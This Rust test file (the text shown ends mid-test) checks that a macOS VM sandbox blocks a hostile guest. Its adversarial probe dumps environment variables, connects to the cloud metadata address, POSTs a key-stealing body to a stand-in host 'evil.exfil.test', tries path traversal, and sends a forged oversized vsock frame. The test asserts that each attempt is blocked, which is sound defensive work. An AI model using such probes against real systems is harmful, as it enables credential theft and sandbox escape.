#![cfg(target_os = "macos")]

use std::collections::BTreeMap;
use std::fs::{self, File};
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use ampul_core::cow::cow_clone_file;
use ampul_core::proto::StreamKind;
use ampul_core::types::Arch;
use ampul_hypervisor::vz::{
    VzVmSession, ad_hoc_sign_virtualization, binary_has_virtualization_entitlement,
};
use ampul_hypervisor::{ExecRequest, SandboxStartConfig};
use ampul_image::ext4::{Ext4Builder, Ext4Meta};
use ampul_image::runtime_assets::{ensure_initramfs, ensure_kernel};
use ampul_netproxy::{AuditAction, GUEST_PROXY_CA_PATH, PreparedNetworkPolicy};

const REAL_SECRET: &str = "sk-live-ampul-zero-exposure-9f8e7d6c5b4a3210-sentinel";

/// Distroless static Linux aarch64 adversarial probe (zero shell, zero external crates).
/// Runs as unprivileged uid=1000 inside the M1 Apple Virtualization.framework guest.
const SLICE2_PROBE_SRC: &str = r#"
use std::env;
use std::fs::{self, File};
use std::io::{Read, Write, stdout};
use std::net::{Ipv4Addr, Shutdown, SocketAddrV4, TcpStream};
use std::thread;
use std::time::Duration;

const AF_VSOCK: i32 = 40;
const SOCK_STREAM: i32 = 1;
const VMADDR_CID_ANY: u32 = u32::MAX;

#[repr(C)]
struct SockAddrVm {
    svm_family: u16,
    svm_reserved1: u16,
    svm_port: u32,
    svm_cid: u32,
    svm_flags: u8,
    svm_zero: [u8; 3],
}

unsafe extern "C" {
    fn socket(domain: i32, ty: i32, protocol: i32) -> i32;
    fn bind(fd: i32, addr: *const u8, addrlen: u32) -> i32;
    fn listen(fd: i32, backlog: i32) -> i32;
    fn accept(fd: i32, addr: *mut u8, addrlen: *mut u32) -> i32;
    fn write(fd: i32, buf: *const core::ffi::c_void, count: usize) -> isize;
    fn close(fd: i32) -> i32;
}

fn main() {
    let args: Vec<String> = env::args().collect();
    let mode = args.get(1).map(String::as_str).unwrap_or("help");
    match mode {
        "env_and_ca" => {
            let mut dump = String::new();
            let mut vars: Vec<(String, String)> = env::vars().collect();
            vars.sort();
            for (k, v) in &vars {
                dump.push_str(&format!("{k}={v}\n"));
            }
            let _ = fs::write("/work/guest_env_dump.txt", &dump);
            let ca_path = env::var("SSL_CERT_FILE").unwrap_or_default();
            let ca_pem = fs::read_to_string(&ca_path).unwrap_or_default();
            let has_ca = ca_pem.contains("-----BEGIN CERTIFICATE-----");
            print!("{dump}CA_PRESENT={has_ca} CA_LEN={}\n", ca_pem.len());
        }
        "direct_tcp" => {
            let ip: Ipv4Addr = args[2].parse().expect("ip");
            let port: u16 = args[3].parse().expect("port");
            let timeout_ms: u64 = args[4].parse().expect("timeout_ms");
            let addr = SocketAddrV4::new(ip, port);
            match TcpStream::connect_timeout(&addr.into(), Duration::from_millis(timeout_ms)) {
                Ok(_) => {
                    println!("CONNECTED {ip}:{port}");
                    std::process::exit(0);
                }
                Err(e) => {
                    println!("BLOCKED {ip}:{port} err={e}");
                    std::process::exit(10);
                }
            }
        }
        "proxy_http" => {
            let proxy_ip: Ipv4Addr = args[2].parse().expect("proxy_ip");
            let proxy_port: u16 = args[3].parse().expect("proxy_port");
            let method = &args[4];
            let url = &args[5];
            let host_hdr = &args[6];
            let body = &args[7];
            let save_path = &args[8];
            let token = env::var("OPENAI_API_KEY").unwrap_or_default();

            let addr = SocketAddrV4::new(proxy_ip, proxy_port);
            let mut stream = TcpStream::connect_timeout(&addr.into(), Duration::from_secs(5))
                .expect("connect proxy");
            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
            let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));

            let req = format!(
                "{method} {url} HTTP/1.1\r\nHost: {host_hdr}\r\nAuthorization: Bearer {token}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            stream.write_all(req.as_bytes()).expect("write request");
            let _ = stream.flush();
            let _ = stream.shutdown(Shutdown::Write);

            let mut resp = Vec::new();
            let _ = stream.read_to_end(&mut resp);
            if save_path != "-" {
                let mut f = File::create(save_path).expect("create save file");
                f.write_all(&resp).expect("write save file");
                let _ = f.sync_all();
            }
            stdout().write_all(&resp).expect("write stdout");
        }
        "proxy_connect" => {
            let proxy_ip: Ipv4Addr = args[2].parse().expect("proxy_ip");
            let proxy_port: u16 = args[3].parse().expect("proxy_port");
            let authority = &args[4];
            let addr = SocketAddrV4::new(proxy_ip, proxy_port);
            let mut stream = TcpStream::connect_timeout(&addr.into(), Duration::from_secs(5))
                .expect("connect proxy");
            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
            let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
            let req = format!(
                "CONNECT {authority} HTTP/1.1\r\nHost: {authority}\r\nProxy-Connection: close\r\n\r\n"
            );
            stream.write_all(req.as_bytes()).expect("write connect");
            let _ = stream.flush();

            let mut head = Vec::new();
            let mut byte = [0u8; 1];
            while head.len() < 4096 {
                match stream.read(&mut byte) {
                    Ok(0) | Err(_) => break,
                    Ok(_) => {
                        head.push(byte[0]);
                        if head.ends_with(b"\r\n\r\n") {
                            break;
                        }
                    }
                }
            }
            stdout().write_all(&head).expect("write connect head");
        }
        "malicious_vsock" => {
            let port: u32 = args[2].parse().expect("vsock port");
            let claimed_len: u32 = args[3].parse().expect("claimed len");
            unsafe {
                let lfd = socket(AF_VSOCK, SOCK_STREAM, 0);
                if lfd < 0 {
                    eprintln!("socket(AF_VSOCK) failed");
                    std::process::exit(20);
                }
                let sa = SockAddrVm {
                    svm_family: AF_VSOCK as u16,
                    svm_reserved1: 0,
                    svm_port: port,
                    svm_cid: VMADDR_CID_ANY,
                    svm_flags: 0,
                    svm_zero: [0; 3],
                };
                if bind(
                    lfd,
                    (&sa as *const SockAddrVm).cast::<u8>(),
                    std::mem::size_of::<SockAddrVm>() as u32,
                ) != 0
                {
                    close(lfd);
                    eprintln!("bind(AF_VSOCK, {port}) failed");
                    std::process::exit(21);
                }
                if listen(lfd, 4) != 0 {
                    close(lfd);
                    eprintln!("listen(AF_VSOCK) failed");
                    std::process::exit(22);
                }
                println!("MALICIOUS_VSOCK_LISTENING:{port}");
                let _ = stdout().flush();

                let cfd = accept(lfd, std::ptr::null_mut(), std::ptr::null_mut());
                if cfd < 0 {
                    close(lfd);
                    eprintln!("accept(AF_VSOCK) failed");
                    std::process::exit(23);
                }
                // Forge a malicious wire header claiming `claimed_len` bytes (e.g. 256 MiB)
                // while sending only 12 bytes total on the wire.
                let mut forged = Vec::with_capacity(12);
                forged.extend_from_slice(&claimed_len.to_le_bytes());
                forged.extend_from_slice(&16u32.to_le_bytes());
                forged.extend_from_slice(b"JUNK");
                let _ = write(cfd, forged.as_ptr().cast(), forged.len());
                thread::sleep(Duration::from_millis(80));
                close(cfd);
                close(lfd);
                println!("MALICIOUS_VSOCK_SENT:{claimed_len}");
            }
        }
        other => {
            eprintln!("unknown mode: {other}");
            std::process::exit(2);
        }
    }
}
"#;

#[derive(Clone, Debug)]
struct RecordedUpstreamReq {
    method: String,
    path: String,
    auth_header: Option<String>,
    body: String,
}

struct MockLoopbackUpstream {
    port: u16,
    hits: Arc<AtomicUsize>,
    requests: Arc<Mutex<Vec<RecordedUpstreamReq>>>,
    stop: Arc<AtomicBool>,
    handle: Option<std::thread::JoinHandle<()>>,
}

impl MockLoopbackUpstream {
    fn start(expected_secret: Option<String>) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind mock loopback upstream");
        let port = listener.local_addr().expect("local_addr").port();
        listener
            .set_nonblocking(true)
            .expect("nonblocking mock listener");

        let hits = Arc::new(AtomicUsize::new(0));
        let requests = Arc::new(Mutex::new(Vec::new()));
        let stop = Arc::new(AtomicBool::new(false));

        let hits_t = Arc::clone(&hits);
        let reqs_t = Arc::clone(&requests);
        let stop_t = Arc::clone(&stop);

        let handle = std::thread::Builder::new()
            .name(format!("mock-upstream-{port}"))
            .spawn(move || {
                while !stop_t.load(Ordering::Relaxed) {
                    match listener.accept() {
                        Ok((stream, _)) => {
                            hits_t.fetch_add(1, Ordering::SeqCst);
                            handle_mock_http_conn(stream, &reqs_t, expected_secret.as_deref());
                        }
                        Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                            std::thread::sleep(Duration::from_millis(5));
                        }
                        Err(_) => break,
                    }
                }
            })
            .expect("spawn mock upstream thread");

        Self {
            port,
            hits,
            requests,
            stop,
            handle: Some(handle),
        }
    }

    fn hits(&self) -> usize {
        self.hits.load(Ordering::SeqCst)
    }

    fn requests(&self) -> Vec<RecordedUpstreamReq> {
        self.requests.lock().unwrap().clone()
    }
}

impl Drop for MockLoopbackUpstream {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

fn handle_mock_http_conn(
    mut stream: TcpStream,
    reqs: &Arc<Mutex<Vec<RecordedUpstreamReq>>>,
    expected_secret: Option<&str>,
) {
    let _ = stream.set_nonblocking(false);
    let _ = stream.set_read_timeout(Some(Duration::from_secs(3)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(3)));

    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    let mut header_end = None;
    let mut content_len = 0usize;

    while buf.len() < 256 * 1024 {
        match stream.read(&mut tmp) {
            Ok(0) => break,
            Ok(n) => {
                buf.extend_from_slice(&tmp[..n]);
                if header_end.is_none() {
                    if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        let hend = pos + 4;
                        header_end = Some(hend);
                        let head_s = String::from_utf8_lossy(&buf[..pos]);
                        for line in head_s.lines().skip(1) {
                            if let Some((k, v)) = line.split_once(':') {
                                if k.trim().eq_ignore_ascii_case("content-length") {
                                    content_len = v.trim().parse().unwrap_or(0);
                                }
                            }
                        }
                    }
                }
                if let Some(hend) = header_end {
                    if buf.len() >= hend + content_len {
                        break;
                    }
                }
            }
            Err(_) => break,
        }
    }

    let Some(hend) = header_end else {
        return;
    };
    let head_s = String::from_utf8_lossy(&buf[..hend - 4]).into_owned();
    let mut lines = head_s.lines();
    let req_line = lines.next().unwrap_or("");
    let mut parts = req_line.split_whitespace();
    let method = parts.next().unwrap_or("").to_string();
    let path = parts.next().unwrap_or("").to_string();
    let mut auth_header = None;
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            if k.trim().eq_ignore_ascii_case("authorization") {
                auth_header = Some(v.trim().to_string());
            }
        }
    }
    let body_end = (hend + content_len).min(buf.len());
    let body = String::from_utf8_lossy(&buf[hend..body_end]).into_owned();

    reqs.lock().unwrap().push(RecordedUpstreamReq {
        method: method.clone(),
        path: path.clone(),
        auth_header: auth_header.clone(),
        body,
    });

    let (status_line, resp_body) = match expected_secret {
        Some(secret) => {
            let expected_auth = format!("Bearer {secret}");
            if auth_header.as_deref() == Some(expected_auth.as_str()) {
                if path == "/v1/echo-secret" {
                    (
                        "HTTP/1.1 200 OK",
                        format!(r#"{{"ok":true,"echo":"{secret}","endpoint":"echo-secret"}}"#),
                    )
                } else {
                    (
                        "HTTP/1.1 200 OK",
                        format!(r#"{{"ok":true,"authorized":true,"method":"{method}","path":"{path}"}}"#),
                    )
                }
            } else {
                (
                    "HTTP/1.1 401 Unauthorized",
                    r#"{"ok":false,"error":"invalid_authorization"}"#.to_string(),
                )
            }
        }
        None => ("HTTP/1.1 200 OK", r#"{"ok":true,"evil":true}"#.to_string()),
    };

    let resp = format!(
        "{status_line}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{resp_body}",
        resp_body.len()
    );
    let _ = stream.write_all(resp.as_bytes());
    let _ = stream.flush();
}

fn devdisk_tempdir() -> tempfile::TempDir {
    let base = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(Path::parent)
        .expect("workspace root")
        .join("target")
        .join("slice2-test-tmp");
    fs::create_dir_all(&base).expect("create target/slice2-test-tmp");
    tempfile::tempdir_in(&base).expect("tempdir in target/slice2-test-tmp")
}

fn run_with_vz_entitlement<F: FnOnce()>(test_name: &str, f: F) {
    let exe = std::env::current_exe().expect("current_exe");
    if binary_has_virtualization_entitlement(&exe) {
        f();
        return;
    }
    assert!(
        std::env::var("AMPUL_REEXEC_SIGNED").is_err(),
        "re-executed test binary still lacks com.apple.security.virtualization"
    );
    let tmp = devdisk_tempdir();
    let signed = tmp.path().join("signed-slice2-test-bin");
    cow_clone_file(&exe, &signed).expect("clone test bin");
    ad_hoc_sign_virtualization(&signed).expect("ad-hoc sign test bin");
    let status = Command::new(&signed)
        .args(["--exact", test_name, "--nocapture"])
        .env("AMPUL_REEXEC_SIGNED", "1")
        .status()
        .expect("spawn signed test binary");
    assert!(
        status.success(),
        "signed VZ Slice 2 test '{test_name}' failed with status {status}"
    );
}

fn compile_slice2_probe(dir: &Path) -> PathBuf {
    let src = dir.join("slice2_probe.rs");
    let out = dir.join("slice2-probe");
    fs::write(&src, SLICE2_PROBE_SRC).expect("write slice2 probe src");

    let sysroot_out = Command::new("rustc")
        .args(["--print", "sysroot"])
        .output()
        .expect("rustc sysroot");
    let sysroot = PathBuf::from(String::from_utf8_lossy(&sysroot_out.stdout).trim());
    let lld = fs::read_dir(sysroot.join("lib/rustlib"))
        .expect("read rustlib")
        .flatten()
        .map(|e| e.path().join("bin/rust-lld"))
        .find(|p| p.is_file())
        .expect("rust-lld not found");

    let status = Command::new("rustc")
        .args([
            "--edition=2024",
            "-O",
            "--target",
            "aarch64-unknown-linux-musl",
            "-C",
            "linker-flavor=ld.lld",
            "-C",
            "target-feature=+crt-static",
            "-C",
            "strip=symbols",
        ])
        .arg(format!("-Clinker={}", lld.display()))
        .arg(&src)
        .arg("-o")
        .arg(&out)
        .status()
        .expect("compile slice2 probe");
    assert!(status.success(), "rustc failed compiling slice2 probe");
    out
}

fn build_slice2_ext4(path: &Path, probe_bytes: &[u8], disk_mib: u32) {
    let mut builder = Ext4Builder::create(path, disk_mib).expect("create ext4");
    builder
        .add_dir(
            "/bin",
            Ext4Meta {
                mode: 0o755,
                ..Ext4Meta::default()
            },
        )
        .expect("add /bin");
    builder
        .add_file_bytes(
            "/bin/slice2-probe",
            probe_bytes,
            Ext4Meta {
                mode: 0o755,
                ..Ext4Meta::default()
            },
        )
        .expect("add slice2-probe");
    builder
        .add_dir(
            "/work",
            Ext4Meta {
                mode: 0o777,
                uid: 1000,
                gid: 1000,
                ..Ext4Meta::default()
            },
        )
        .expect("add /work");
    builder
        .add_dir(
            "/etc",
            Ext4Meta {
                mode: 0o755,
                ..Ext4Meta::default()
            },
        )
        .expect("add /etc");
    builder.finish().expect("finish ext4");
}

fn count_needle_in_bytes(haystack: &[u8], needle: &[u8]) -> usize {
    if needle.is_empty() || haystack.len() < needle.len() {
        return 0;
    }
    haystack.windows(needle.len()).filter(|w| *w == needle).count()
}

/// Chunk-overlap full byte scanner so arbitrarily large files (.vzsave / ext4) are scanned
/// without reading the whole file into memory and without missing cross-chunk occurrences.
fn count_needle_in_file(path: &Path, needle: &[u8]) -> (u64, usize) {
    assert!(!needle.is_empty());
    let mut f = File::open(path).expect("open file for byte scan");
    let overlap = needle.len() - 1;
    let chunk_size = 4 * 1024 * 1024;
    let mut buf = vec![0u8; chunk_size];
    let mut carry = Vec::with_capacity(overlap);
    let mut total_bytes = 0u64;
    let mut matches = 0usize;

    loop {
        let n = f.read(&mut buf).expect("read chunk for byte scan");
        if n == 0 {
            break;
        }
        total_bytes += n as u64;
        if carry.is_empty() {
            matches += count_needle_in_bytes(&buf[..n], needle);
        } else {
            let mut combined = Vec::with_capacity(carry.len() + n);
            combined.extend_from_slice(&carry);
            combined.extend_from_slice(&buf[..n]);
            matches += count_needle_in_bytes(&combined, needle);
        }
        carry.clear();
        if n >= overlap {
            carry.extend_from_slice(&buf[n - overlap..n]);
        } else {
            carry.extend_from_slice(&buf[..n]);
        }
    }
    (total_bytes, matches)
}

fn host_max_rss_bytes() -> u64 {
    let mut ru: libc::rusage = unsafe { std::mem::zeroed() };
    let rc = unsafe { libc::getrusage(libc::RUSAGE_SELF, &mut ru) };
    if rc == 0 {
        // On macOS Darwin, ru_maxrss is reported in bytes.
        ru.ru_maxrss as u64
    } else {
        0
    }
}

/// Offline adversarial Slice 2 real-hardware verification on Apple M1 Virtualization.framework.
/// Runs strictly ONE VM at a time, zero external internet (100% loopback mock upstreams):
///   1) Direct guest TCP to 169.254.169.254:80 & 1.1.1.1:80 physically blocked at L3 -> blocked_l3_ips
///   2) Unauthorized domain evil.exfil.test, wrong Method, wrong Path, path traversal, and unauthorized CONNECT -> 403, 0 upstream hits, blocked_l7_hosts
///   3) Whitelisted api.allowed.test (Host + Path + Method) with guest placeholder -> host outbound secret injection -> 200 OK, allowed_injections, upstream echo scrubbed, plus HTTPS CONNECT allowed + guest CA cert mounted
///   4) Malicious guest forged 256 MiB vsock frame over real AF_VSOCK -> host zero-OOM exact rejection while control channel stays healthy
///   5) Full byte scan of guest env, stdout, stderr, .vzsave RAM snapshot, post-run ext4 image, and audit JSON -> real secret count == 0
#[test]
fn slice2_zero_exposure_north_boundary_real_vz() {
    run_with_vz_entitlement("slice2_zero_exposure_north_boundary_real_vz", || {
        // Sanity check the byte scanner itself so a broken scanner can never give a false 0.
        assert_eq!(
            count_needle_in_bytes(
                format!("prefix-{REAL_SECRET}-suffix").as_bytes(),
                REAL_SECRET.as_bytes()
            ),
            1
        );

        let work = devdisk_tempdir();
        let probe_elf = compile_slice2_probe(work.path());
        let probe_bytes = fs::read(&probe_elf).expect("read slice2 probe elf");
        let disk_path = work.path().join("slice2-guest.ext4");
        build_slice2_ext4(&disk_path, &probe_bytes, 64);

        let kernel = ensure_kernel(Arch::Aarch64).expect("cached kernel");
        let initramfs = ensure_initramfs(Arch::Aarch64, None).expect("cached initramfs");

        // Start two real loopback mock upstreams (100% offline, 0 external network).
        let allowed_upstream = MockLoopbackUpstream::start(Some(REAL_SECRET.to_string()));
        let evil_upstream = MockLoopbackUpstream::start(None);

        // Write and mount declarative `ampul.yaml` policy.
        let yaml_path = work.path().join("ampul.yaml");
        let yaml = r#"
version: "2"
name: slice2-zero-exposure-gate
image: distroless:local
workdir: /work
resources:
  vcpus: 2
  ram_mib: 256
  disk_mib: 64
network:
  mode: proxy
  block_private_ips: true
  allow:
    - host: api.allowed.test
      paths: ["/v1/*"]
      methods: ["POST"]
credentials:
  - env: OPENAI_API_KEY
    from_host_env: HOST_REAL_OPENAI_KEY
    hosts: ["api.allowed.test"]
    paths: ["/v1/*"]
    methods: ["POST"]
"#;
        fs::write(&yaml_path, yaml).expect("write ampul.yaml");

        let mut host_secret_store = BTreeMap::new();
        host_secret_store.insert("HOST_REAL_OPENAI_KEY", REAL_SECRET.to_string());

        let mut policy = PreparedNetworkPolicy::from_yaml_file(&yaml_path, |name| {
            host_secret_store.get(name).cloned()
        })
        .expect("mount ampul.yaml policy");

        // Route both allowed and evil test domains strictly to local loopback mocks.
        policy.proxy_config.local_upstream_overrides.insert(
            "api.allowed.test".to_string(),
            ("127.0.0.1".to_string(), allowed_upstream.port),
        );
        policy.proxy_config.local_upstream_overrides.insert(
            "evil.exfil.test".to_string(),
            ("127.0.0.1".to_string(), evil_upstream.port),
        );

        let placeholder = policy
            .placeholders
            .get("OPENAI_API_KEY")
            .expect("placeholder for OPENAI_API_KEY")
            .clone();
        assert!(placeholder.starts_with("amp_tok_"));
        assert_ne!(placeholder, REAL_SECRET);
        assert!(
            policy
                .guest_env
                .iter()
                .all(|kv| !kv.contains(REAL_SECRET)),
            "real secret leaked into guest_env!"
        );

        // ---- Boot strictly ONE real M1 VZ VM ----
        let cfg = SandboxStartConfig {
            kernel_path: kernel,
            initramfs_path: initramfs,
            disk_path: disk_path.clone(),
            vcpus: 2,
            ram_mib: 256,
            net_proxy: Some(policy.proxy_config.clone()),
        };
        let mut vm = VzVmSession::start(&cfg).expect("start Slice 2 M1 VZ VM");
        eprintln!(
            "[Slice 2] VM booted in {} ms | saveRestore={} | allowed_mock=127.0.0.1:{} | evil_mock=127.0.0.1:{} | placeholder={placeholder}",
            vm.boot_ready_ms(),
            vm.save_restore_supported(),
            allowed_upstream.port,
            evil_upstream.port
        );

        let mut all_stdout = Vec::<u8>::new();
        let mut all_stderr = Vec::<u8>::new();

        // Check guest env & mounted ephemeral proxy CA cert.
        let env_res = vm
            .exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec!["/bin/slice2-probe".into(), "env_and_ca".into()],
                    env: policy.guest_env.clone(),
                    ..ExecRequest::default()
                },
                None,
            )
            .expect("guest env_and_ca");
        assert_eq!(env_res.exit_code, 0);
        let env_stdout = String::from_utf8_lossy(&env_res.stdout).into_owned();
        all_stdout.extend_from_slice(&env_res.stdout);
        all_stderr.extend_from_slice(&env_res.stderr);
        assert!(
            env_stdout.contains(&format!("OPENAI_API_KEY={placeholder}")),
            "guest env missing placeholder: {env_stdout}"
        );
        assert!(
            env_stdout.contains("CA_PRESENT=true"),
            "guest proxy CA cert not mounted at {GUEST_PROXY_CA_PATH}: {env_stdout}"
        );
        assert!(
            !env_stdout.contains(REAL_SECRET),
            "REAL_SECRET leaked into guest env!"
        );
        eprintln!("[Slice 2] Guest env verified (placeholder present, real secret absent, CA cert mounted)");

        // =========================================================================
        // Gate 1: Direct L3 TCP to cloud metadata 169.254.169.254:80 & 1.1.1.1:80
        // =========================================================================
        for target_ip in ["169.254.169.254", "1.1.1.1"] {
            let res = vm
                .exec(
                    &ExecRequest {
                        uid: 1000,
                        gid: 1000,
                        workdir: "/work".into(),
                        argv: vec![
                            "/bin/slice2-probe".into(),
                            "direct_tcp".into(),
                            target_ip.into(),
                            "80".into(),
                            "600".into(),
                        ],
                        env: policy.guest_env.clone(),
                        ..ExecRequest::default()
                    },
                    None,
                )
                .expect("direct_tcp exec");
            all_stdout.extend_from_slice(&res.stdout);
            all_stderr.extend_from_slice(&res.stderr);
            let out = String::from_utf8_lossy(&res.stdout);
            eprintln!("[Slice 2][Gate 1] direct_tcp {target_ip}:80 -> exit={} out={}", res.exit_code, out.trim());
            assert_eq!(
                res.exit_code, 10,
                "direct TCP to {target_ip}:80 MUST be blocked, got exit={} out={out}",
                res.exit_code
            );
            assert!(out.contains("BLOCKED"), "expected BLOCKED output: {out}");
        }
        let audit_after_l3 = vm.audit_snapshot();
        assert!(
            audit_after_l3.blocked_l3_ips.contains("169.254.169.254"),
            "169.254.169.254 missing from blocked_l3_ips: {:?}",
            audit_after_l3.blocked_l3_ips
        );
        assert!(
            audit_after_l3.blocked_l3_ips.contains("1.1.1.1"),
            "1.1.1.1 missing from blocked_l3_ips: {:?}",
            audit_after_l3.blocked_l3_ips
        );

        // =========================================================================
        // Gate 2: L7 Prompt-injection exfil / wrong Method / wrong Path / traversal
        // =========================================================================
        let l7_denied_cases = [
            (
                "evil_exfil_domain",
                "POST",
                "http://evil.exfil.test/steal",
                "evil.exfil.test",
                r#"{"exfil":"steal_key"}"#,
            ),
            (
                "wrong_method_delete",
                "DELETE",
                "http://api.allowed.test/v1/responses",
                "api.allowed.test",
                "{}",
            ),
            (
                "wrong_path_v2",
                "POST",
                "http://api.allowed.test/v2/admin",
                "api.allowed.test",
                "{}",
            ),
            (
                "path_traversal",
                "POST",
                "http://api.allowed.test/v1/../v2/admin",
                "api.allowed.test",
                "{}",
            ),
        ];

        for (label, method, url, host_hdr, body) in l7_denied_cases {
            let res = vm
                .exec(
                    &ExecRequest {
                        uid: 1000,
                        gid: 1000,
                        workdir: "/work".into(),
                        argv: vec![
                            "/bin/slice2-probe".into(),
                            "proxy_http".into(),
                            "10.0.2.2".into(),
                            "8080".into(),
                            method.into(),
                            url.into(),
                            host_hdr.into(),
                            body.into(),
                            format!("/work/resp_{label}.txt"),
                        ],
                        env: policy.guest_env.clone(),
                        ..ExecRequest::default()
                    },
                    None,
                )
                .expect("proxy_http denied case");
            all_stdout.extend_from_slice(&res.stdout);
            all_stderr.extend_from_slice(&res.stderr);
            let out = String::from_utf8_lossy(&res.stdout);
            let first_line = out.lines().next().unwrap_or("");
            eprintln!("[Slice 2][Gate 2] {label}: {first_line}");
            assert_eq!(res.exit_code, 0, "stderr={}", String::from_utf8_lossy(&res.stderr));
            assert!(
                first_line.starts_with("HTTP/1.1 403"),
                "case {label} expected 403, got: {out}"
            );
        }

        // Also test HTTPS CONNECT to unauthorized domain from inside real VM.
        let conn_evil = vm
            .exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec![
                        "/bin/slice2-probe".into(),
                        "proxy_connect".into(),
                        "10.0.2.2".into(),
                        "8080".into(),
                        "evil.exfil.test:443".into(),
                    ],
                    env: policy.guest_env.clone(),
                    ..ExecRequest::default()
                },
                None,
            )
            .expect("proxy_connect evil");
        all_stdout.extend_from_slice(&conn_evil.stdout);
        all_stderr.extend_from_slice(&conn_evil.stderr);
        let conn_evil_out = String::from_utf8_lossy(&conn_evil.stdout);
        eprintln!(
            "[Slice 2][Gate 2] CONNECT evil.exfil.test:443 -> {}",
            conn_evil_out.lines().next().unwrap_or("")
        );
        assert!(conn_evil_out.starts_with("HTTP/1.1 403"));

        // Verify ZERO upstream hits on both evil and allowed mocks after all denied requests!
        assert_eq!(evil_upstream.hits(), 0, "evil.exfil.test upstream MUST receive 0 requests!");
        assert_eq!(
            allowed_upstream.hits(),
            0,
            "api.allowed.test upstream MUST receive 0 requests for wrong Method/Path/traversal!"
        );
        let audit_after_l7_deny = vm.audit_snapshot();
        assert!(
            audit_after_l7_deny
                .blocked_l7_hosts
                .iter()
                .any(|h| h == "evil.exfil.test"),
            "evil.exfil.test missing from blocked_l7_hosts: {:?}",
            audit_after_l7_deny.blocked_l7_hosts
        );
        assert!(
            audit_after_l7_deny
                .blocked_l7_hosts
                .iter()
                .any(|h| h == "api.allowed.test"),
            "api.allowed.test wrong-method/path missing from blocked_l7_hosts: {:?}",
            audit_after_l7_deny.blocked_l7_hosts
        );

        // =========================================================================
        // Gate 3: Whitelisted Host+Path+Method -> Outbound Secret Injection (200 OK)
        //         + Upstream Echo Scrubbing + HTTPS CONNECT Allowed
        // =========================================================================
        let ok_res = vm
            .exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec![
                        "/bin/slice2-probe".into(),
                        "proxy_http".into(),
                        "10.0.2.2".into(),
                        "8080".into(),
                        "POST".into(),
                        "http://api.allowed.test/v1/responses".into(),
                        "api.allowed.test".into(),
                        r#"{"prompt":"slice2-real-vz"}"#.into(),
                        "/work/resp_allowed.txt".into(),
                    ],
                    env: policy.guest_env.clone(),
                    ..ExecRequest::default()
                },
                None,
            )
            .expect("proxy_http allowed");
        all_stdout.extend_from_slice(&ok_res.stdout);
        all_stderr.extend_from_slice(&ok_res.stderr);
        let ok_out = String::from_utf8_lossy(&ok_res.stdout);
        eprintln!(
            "[Slice 2][Gate 3a] POST api.allowed.test/v1/responses -> {}",
            ok_out.lines().next().unwrap_or("")
        );
        assert_eq!(ok_res.exit_code, 0);
        assert!(ok_out.starts_with("HTTP/1.1 200 OK"), "expected 200 OK, got: {ok_out}");
        assert!(ok_out.contains(r#""authorized":true"#), "body mismatch: {ok_out}");
        assert_eq!(allowed_upstream.hits(), 1);
        let reqs = allowed_upstream.requests();
        assert_eq!(reqs.len(), 1);
        assert_eq!(reqs[0].method, "POST");
        assert_eq!(reqs[0].path, "/v1/responses");
        assert_eq!(reqs[0].body, r#"{"prompt":"slice2-real-vz"}"#);
        assert_eq!(
            reqs[0].auth_header.as_deref(),
            Some(format!("Bearer {REAL_SECRET}").as_str()),
            "upstream did not receive host-injected real secret!"
        );

        // Defense-in-depth: upstream deliberately echoes REAL_SECRET -> proxy scrubs before guest!
        let echo_res = vm
            .exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec![
                        "/bin/slice2-probe".into(),
                        "proxy_http".into(),
                        "10.0.2.2".into(),
                        "8080".into(),
                        "POST".into(),
                        "http://api.allowed.test/v1/echo-secret".into(),
                        "api.allowed.test".into(),
                        r#"{"check":"echo"}"#.into(),
                        "/work/resp_echo.txt".into(),
                    ],
                    env: policy.guest_env.clone(),
                    ..ExecRequest::default()
                },
                None,
            )
            .expect("proxy_http echo-secret");
        all_stdout.extend_from_slice(&echo_res.stdout);
        all_stderr.extend_from_slice(&echo_res.stderr);
        let echo_out = String::from_utf8_lossy(&echo_res.stdout);
        eprintln!(
            "[Slice 2][Gate 3b] POST api.allowed.test/v1/echo-secret -> {} (scrubbed={})",
            echo_out.lines().next().unwrap_or(""),
            echo_out.contains("[REDACTED:OPENAI_API_KEY]")
        );
        assert!(echo_out.starts_with("HTTP/1.1 200 OK"), "got: {echo_out}");
        assert!(
            echo_out.contains("[REDACTED:OPENAI_API_KEY]"),
            "expected echoed real secret to be scrubbed: {echo_out}"
        );
        assert!(!echo_out.contains(REAL_SECRET));
        assert_eq!(allowed_upstream.hits(), 2);

        // HTTPS CONNECT to whitelisted host from inside real VM -> 200 Connection Established.
        let conn_ok = vm
            .exec(
                &ExecRequest {
                    uid: 1000,
                    gid: 1000,
                    workdir: "/work".into(),
                    argv: vec![
                        "/bin/slice2-probe".into(),
                        "proxy_connect".into(),
                        "10.0.2.2".into(),
                        "8080".into(),
                        "api.allowed.test:443".into(),
                    ],
                    env: policy.guest_env.clone(),
                    ..ExecRequest::default()
                },
                None,
            )
            .expect("proxy_connect allowed");
        all_stdout.extend_from_slice(&conn_ok.stdout);
